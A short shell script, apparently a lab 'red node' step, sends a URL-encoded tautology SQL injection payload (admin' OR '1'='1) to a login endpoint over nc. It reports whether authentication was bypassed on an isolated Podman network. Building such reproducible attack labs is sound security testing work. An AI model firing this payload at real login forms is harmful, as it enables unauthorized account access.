#!/bin/sh
# Red node step for sqli-podman: exercises tautology SQLi against target:8080
# over the private --internal Podman network (never host, never internet).
set -eu

resp="$(printf 'GET /login?user=admin%%27+OR+%%271%%27%%3D%%271 HTTP/1.0\r\nHost: target\r\n\r\n' | nc -w 3 target 8080 2>&1 || true)"
if printf '%s' "$resp" | grep -q 'auth=bypassed'; then
    printf 'attack=reproduced target=target:8080 detail=tautology_bypass\n'
    exit 0
fi
printf 'attack=failed target=target:8080\n'
exit 1
